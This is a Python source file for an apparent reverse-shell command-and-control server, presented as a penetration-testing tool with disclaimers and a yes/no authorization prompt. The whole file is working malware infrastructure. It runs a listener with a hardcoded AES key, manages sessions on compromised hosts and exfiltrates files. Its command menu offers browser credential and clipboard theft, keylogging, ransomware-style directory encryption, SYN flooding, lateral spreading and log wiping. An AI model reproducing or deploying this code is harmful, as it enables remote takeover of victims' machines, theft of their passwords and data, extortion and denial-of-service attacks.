#!/usr/bin/env python3
"""
Advanced Reverse Shell C2 Server
=================================
Professional Command & Control server for authorized penetration testing.

⚠️ LEGAL DISCLAIMER ⚠️
This tool is designed EXCLUSIVELY for:
- Authorized penetration testing
- Security research in controlled environments
- Educational purposes with explicit permission

Unauthorized use is ILLEGAL and punishable under computer fraud and abuse laws.
Use only on systems you own or have written authorization to test.

Author: Sergios9494
GitHub: https://github.com/Sergios9494
License: Educational Use Only
"""

import socket
import json
import base64
import threading
import os
import sys
from termcolor import colored
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from typing import List, Dict, Any, Optional
import logging
from datetime import datetime

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('c2_server.log'),
        logging.StreamHandler()
    ]
)

# ==================== CONFIGURATION ====================
class Config:
    """Server configuration"""
    HOST = '0.0.0.0'
    PORT = 4444
    AES_KEY = b'ThisIsA32ByteIVForAES256Encrypt!'  # Change in production!
    AES_IV = b'ThisIsA16ByteIV!'                    # Change in production!
    MAX_BUFFER = 4096
    CONNECTION_TIMEOUT = 300

# ==================== ENCRYPTION ====================
class CryptoHandler:
    """Handle AES encryption/decryption"""
    
    @staticmethod
    def encrypt(data: str, key: bytes, iv: bytes) -> str:
        """Encrypt data using AES-256-CBC"""
        try:
            cipher = AES.new(key, AES.MODE_CBC, iv)
            encrypted_data = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
            return base64.b64encode(encrypted_data).decode('utf-8')
        except Exception as e:
            logging.error(f"Encryption error: {e}")
            raise

    @staticmethod
    def decrypt(encrypted_data: str, key: bytes, iv: bytes) -> str:
        """Decrypt AES-256-CBC data"""
        try:
            cipher = AES.new(key, AES.MODE_CBC, iv)
            decrypted_data = unpad(cipher.decrypt(base64.b64decode(encrypted_data)), AES.block_size)
            return decrypted_data.decode('utf-8')
        except Exception as e:
            logging.error(f"Decryption error: {e}")
            raise

# ==================== C2 SERVER ====================
class C2Server:
    """Command and Control Server"""
    
    def __init__(self):
        self.targets: List[socket.socket] = []
        self.ips: List[tuple] = []
        self.clients = 0
        self.stop_server = False
        self.crypto = CryptoHandler()
        self.lock = threading.Lock()
        
    def send_to_all(self, data: Any) -> None:
        """Send data to all connected targets"""
        json_data = json.dumps(data)
        disconnected = []
        
        with self.lock:
            for i, target in enumerate(self.targets):
                try:
                    encrypted_data = self.crypto.encrypt(json_data, Config.AES_KEY, Config.AES_IV)
                    target.send(encrypted_data.encode('utf-8'))
                except Exception as e:
                    logging.error(f"Failed to send to {self.ips[i]}: {e}")
                    disconnected.append((target, self.ips[i]))
            
            # Remove disconnected targets
            for target, ip in disconnected:
                if target in self.targets:
                    idx = self.targets.index(target)
                    self.targets.pop(idx)
                    self.ips.pop(idx)
                    target.close()

    def send(self, target: socket.socket, data: Any) -> bool:
        """Send data to specific target"""
        try:
            json_data = json.dumps(data)
            encrypted_data = self.crypto.encrypt(json_data, Config.AES_KEY, Config.AES_IV)
            target.send(encrypted_data.encode('utf-8'))
            return True
        except Exception as e:
            logging.error(f"Send error: {e}")
            return False

    def receive(self, target: socket.socket) -> Optional[Dict]:
        """Receive data from target"""
        encrypted_data = ''
        while True:
            try:
                chunk = target.recv(Config.MAX_BUFFER).decode('utf-8')
                if not chunk:
                    return None
                encrypted_data += chunk
                decrypted = self.crypto.decrypt(encrypted_data, Config.AES_KEY, Config.AES_IV)
                return json.loads(decrypted)
            except ValueError:
                continue
            except Exception as e:
                logging.error(f'Receive error: {e}')
                return None

    def handle_session(self, target: socket.socket, ip: tuple) -> None:
        """Handle interactive session with target"""
        logging.info(f"[+] Starting session with {ip}")
        
        while True:
            try:
                command = input(f'{colored("Shell", "red")}#~{colored(str(ip), "cyan")}: ')
                
                if not command.strip():
                    continue
                
                self.send(target, command)
                
                if command == 'exit':
                    logging.info("[+] Returning to center...")
                    break
                
                # Handle special commands
                if command.startswith('cd') and len(command) > 2:
                    confirmation = self.receive(target)
                    if confirmation:
                        print(confirmation)
                
                elif command.startswith('download'):
                    file_data = self.receive(target)
                    if file_data and 'file_data' in file_data:
                        filename = command.split()[1] if len(command.split()) > 1 else 'downloaded_file'
                        with open(filename, 'wb') as f:
                            f.write(base64.b64decode(file_data['file_data']))
                        print(colored(f"[+] File downloaded: {filename}", "green"))
                    elif file_data and 'error' in file_data:
                        print(colored(f"[-] {file_data['error']}", "red"))
                
                elif command.startswith('upload'):
                    if len(command.split()) < 2:
                        print(colored("[-] Usage: upload <filepath>", "red"))
                        continue
                    
                    file_path = command.split()[1]
                    if os.path.exists(file_path):
                        with open(file_path, 'rb') as f:
                            file_data = f.read()
                        self.send(target, {
                            "action": "upload",
                            "file_data": base64.b64encode(file_data).decode('utf-8'),
                            "file_name": os.path.basename(file_path)
                        })
                        response = self.receive(target)
                        if response:
                            print(colored(f"[+] {response}", "green"))
                    else:
                        print(colored("[-] File does not exist", "red"))
                
                elif command in ['encrypt_dir', 'decrypt_dir']:
                    while True:
                        progress = self.receive(target)
                        if not progress:
                            break
                        if 'progress' in progress:
                            print(colored(progress['progress'], "yellow"))
                        elif 'message' in progress:
                            print(colored(progress['message'], "green"))
                            break
                
                elif command in ['steal_creds', 'steal_info', 'steal_clipboard', 'network_info']:
                    result = self.receive(target)
                    if result:
                        self._display_steal_results(result)
                
                else:
                    result = self.receive(target)
                    if result is not None:
                        print(result)
                        
            except KeyboardInterrupt:
                print("\n[!] Session interrupted")
                break
            except Exception as e:
                logging.error(f'Session error: {e}')
                break

    def _display_steal_results(self, result: Dict) -> None:
        """Display results from info stealing commands"""
        print(colored(f"\n[+] {result.get('message', 'Results:')}", "green"))
        
        if 'credentials' in result:
            print(colored("\n=== CREDENTIALS ===", "yellow"))
            for cred in result['credentials']:
                print(f"  Profile: {cred.get('profile', 'N/A')}")
                print(f"  URL: {cred.get('url', 'N/A')}")
                print(f"  Username: {cred.get('username', 'N/A')}")
                print(f"  Password: {cred.get('password', 'N/A')}")
                print("-" * 50)
        
        elif 'info' in result:
            print(colored("\n=== SYSTEM INFO ===", "yellow"))
            for key, value in result['info'].items():
                print(f"  {key}: {value}")
        
        elif 'clipboard' in result:
            print(colored("\n=== CLIPBOARD ===", "yellow"))
            print(f"  Content: {result['clipboard']}")
        
        elif 'network_info' in result:
            print(colored("\n=== NETWORK INFO ===", "yellow"))
            for interface, details in result['network_info'].items():
                print(f"  Interface: {interface}")
                for k, v in details.items():
                    print(f"    {k}: {v}")

    def accept_connections(self, sock: socket.socket) -> None:
        """Accept incoming connections"""
        logging.info(f"[+] Listening on {Config.HOST}:{Config.PORT}")
        
        while not self.stop_server:
            sock.settimeout(1)
            try:
                target, ip = sock.accept()
                with self.lock:
                    self.targets.append(target)
                    self.ips.append(ip)
                    self.clients += 1
                logging.info(f"[+] New connection: {ip}")
            except socket.timeout:
                pass
            except Exception as e:
                if not self.stop_server:
                    logging.error(f'Accept error: {e}')

    def update_targets(self) -> None:
        """Check and remove disconnected targets"""
        disconnected = []
        
        with self.lock:
            for i, target in enumerate(self.targets):
                try:
                    target.send(b'')
                except Exception:
                    logging.info(f"[-] Session {i} ({self.ips[i]}) disconnected")
                    disconnected.append((i, target, self.ips[i]))
            
            for i, target, ip in reversed(disconnected):
                self.targets.pop(i)
                self.ips.pop(i)
                target.close()

    def display_help(self) -> None:
        """Display help menu"""
        help_text = """
╔═══════════════════════════════════════════════════════════════════════╗
║                    C2 SERVER COMMAND REFERENCE                        ║
╠═══════════════════════════════════════════════════════════════════════╣
║ CENTER COMMANDS:                                                      ║
║   targets               - List all connected targets                  ║
║   session <id>          - Connect to target session (e.g., session 0) ║
║   sendall <cmd>         - Send command to all targets                 ║
║   clear                 - Clear screen                                ║
║   quit                  - Shutdown server and close connections       ║
║   help                  - Show this help menu                         ║
╠═══════════════════════════════════════════════════════════════════════╣
║ SHELL COMMANDS (in active session):                                  ║
║   exit                  - Return to center                            ║
║   check_priv            - Check privilege level                      ║
║   download <file>       - Download file from target                   ║
║   upload <file>         - Upload file to target                       ║
║   start_keylogger       - Start keylogger (Windows only)              ║
║   stop_keylogger        - Stop keylogger                              ║
║   encrypt_dir <path>    - Encrypt directory                           ║
║   decrypt_dir <path>    - Decrypt directory                           ║
║   syn_flood <ip> <port> - Start SYN flood attack                      ║
║   stop_syn_flood        - Stop SYN flood                              ║
║   steal_creds           - Extract browser passwords                   ║
║   steal_clipboard       - Capture clipboard content                   ║
║   steal_info            - Get system information                      ║
║   network_info          - Get network configuration                   ║
║   scan_network <cidr>   - Scan network (e.g., 192.168.1.0/24)        ║
║   port_scan <ip> <s> <e>- Port scan (e.g., port_scan 10.10.10.1 1 1000)║
║   spread <cidr>         - Attempt lateral movement                    ║
║   anti_forensics        - Clear logs (requires admin)                 ║
║   reboot                - Reboot target system                        ║
║   turn_off              - Shutdown target system                      ║
╚═══════════════════════════════════════════════════════════════════════╝
        """
        print(colored(help_text, "cyan"))

    def run(self) -> None:
        """Main server loop"""
        # Display banner
        banner = f"""
{colored('╔══════════════════════════════════════════════════════════════════╗', 'red')}
{colored('║', 'red')}        {colored('ADVANCED C2 SERVER - PENETRATION TESTING FRAMEWORK', 'yellow', attrs=['bold'])}      {colored('║', 'red')}
{colored('╠══════════════════════════════════════════════════════════════════╣', 'red')}
{colored('║', 'red')}  {colored('⚠️  FOR AUTHORIZED SECURITY TESTING ONLY', 'red', attrs=['bold'])}                    {colored('║', 'red')}
{colored('║', 'red')}  Version: 2.0                                                  {colored('║', 'red')}
{colored('║', 'red')}  Author: Sergios9494                                           {colored('║', 'red')}
{colored('║', 'red')}  GitHub: https://github.com/Sergios9494                        {colored('║', 'red')}
{colored('╚══════════════════════════════════════════════════════════════════╝', 'red')}
        """
        print(banner)
        
        # Create socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            sock.bind((Config.HOST, Config.PORT))
            sock.listen(5)
        except Exception as e:
            logging.error(f"Failed to start server: {e}")
            return
        
        # Start connection handler thread
        accept_thread = threading.Thread(target=self.accept_connections, args=(sock,))
        accept_thread.daemon = True
        accept_thread.start()
        
        # Main command loop
        try:
            while True:
                command = input(f'{colored("* Center", "green", attrs=["bold"])}: ').strip()
                
                if not command:
                    continue
                
                if command == 'targets':
                    self.update_targets()
                    if not self.targets:
                        print(colored("[-] No active targets", "yellow"))
                    else:
                        print(colored("\n=== ACTIVE TARGETS ===", "cyan"))
                        for count, ip in enumerate(self.ips):
                            print(f"  Session {colored(str(count), 'yellow')} <---> {colored(str(ip), 'green')}")
                        print()
                
                elif command == 'clear':
                    os.system('cls' if os.name == 'nt' else 'clear')
                
                elif command == 'help':
                    self.display_help()
                
                elif command.startswith('session'):
                    try:
                        num = int(command.split()[1])
                        if 0 <= num < len(self.targets):
                            self.handle_session(self.targets[num], self.ips[num])
                        else:
                            print(colored('[-] Invalid session number', 'red'))
                    except (IndexError, ValueError):
                        print(colored('[-] Usage: session <number>', 'red'))
                
                elif command == 'quit':
                    print(colored("[!] Shutting down server...", "yellow"))
                    self.stop_server = True
                    for target in self.targets:
                        try:
                            target.close()
                        except:
                            pass
                    sock.close()
                    break
                
                elif command.startswith('sendall '):
                    try:
                        cmd = command.split(' ', 1)[1]
                        self.send_to_all(cmd)
                        print(colored(f"[+] Sent to {len(self.targets)} targets", "green"))
                    except IndexError:
                        print(colored('[-] Usage: sendall <command>', 'red'))
                
                else:
                    print(colored('[-] Unknown command. Type "help" for available commands', 'red'))
                    
        except KeyboardInterrupt:
            print(colored("\n[!] Server interrupted by user", "yellow"))
        finally:
            self.stop_server = True
            sock.close()
            logging.info("[+] Server shutdown complete")

# ==================== MAIN ====================
if __name__ == '__main__':
    print(colored("\n⚠️  WARNING: This tool is for authorized penetration testing only!", "red", attrs=["bold"]))
    print(colored("Unauthorized access to computer systems is illegal.\n", "red"))
    
    response = input("Do you have authorization to use this tool? (yes/no): ").lower()
    if response != 'yes':
        print(colored("[!] Authorization required. Exiting...", "red"))
        sys.exit(1)
    
    server = C2Server()
    server.run()
